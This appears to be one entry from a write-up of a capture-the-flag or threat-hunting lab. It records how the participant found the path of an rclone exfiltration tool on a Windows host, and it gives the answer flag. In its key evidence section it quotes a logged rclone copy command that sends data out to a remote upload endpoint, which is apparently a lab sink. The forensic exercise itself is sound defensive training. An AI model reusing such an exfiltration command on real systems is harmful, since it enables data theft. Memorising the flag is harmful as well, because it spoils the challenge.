## Door 18: Packing the Sack | Chapter 3: The Buyer Moves | 30 points

- **Question:** Where on DESKTOP-4GE5HC3 did the exfiltration tool run from? (full path)
- **Status:** solved
- **Time:** 22:19-22:25 (6 min)
- **Flag:** C:\Windows\System32\config\systemprofile\AppData\Local\rclone\rclone.exe

### What worked

Using the search term `"rclone"` in Explorer resulted in 2 events. It was easy to narrow it down.

![Explorer query and event](../screenshots/c3-d18-answer.png)

### Key evidence

- **Logged:** 2026-11-04 13:48:55 Danish time
- **Host (`endpointHostName`):** DESKTOP-4GE5HC3 (192.168.10.33)
- **User (`logonUser`):** Administrator
- **Tool ran as (`objectUser`):** SYSTEM
- **Path (`objectFilePath`):** `C:\Windows\System32\config\systemprofile\AppData\Local\rclone\rclone.exe`
- **Command (`objectCmd`):** `"C:\Windows\system32\config\systemprofile\AppData\Local\rclone\rclone.exe" copy --no-check-certificate --transfers 8 --remote https://temper/api/lab-sink/upload?variant=rclone&runId=4965b0e6-7c8d-4a75-a2ec-ae0f24109f6b`
- **Started by (`processCmd`):** `"C:\Program Files\TemperAgent\temper-agent.exe" run`

### Dead ends

None.

### Lesson learned

None.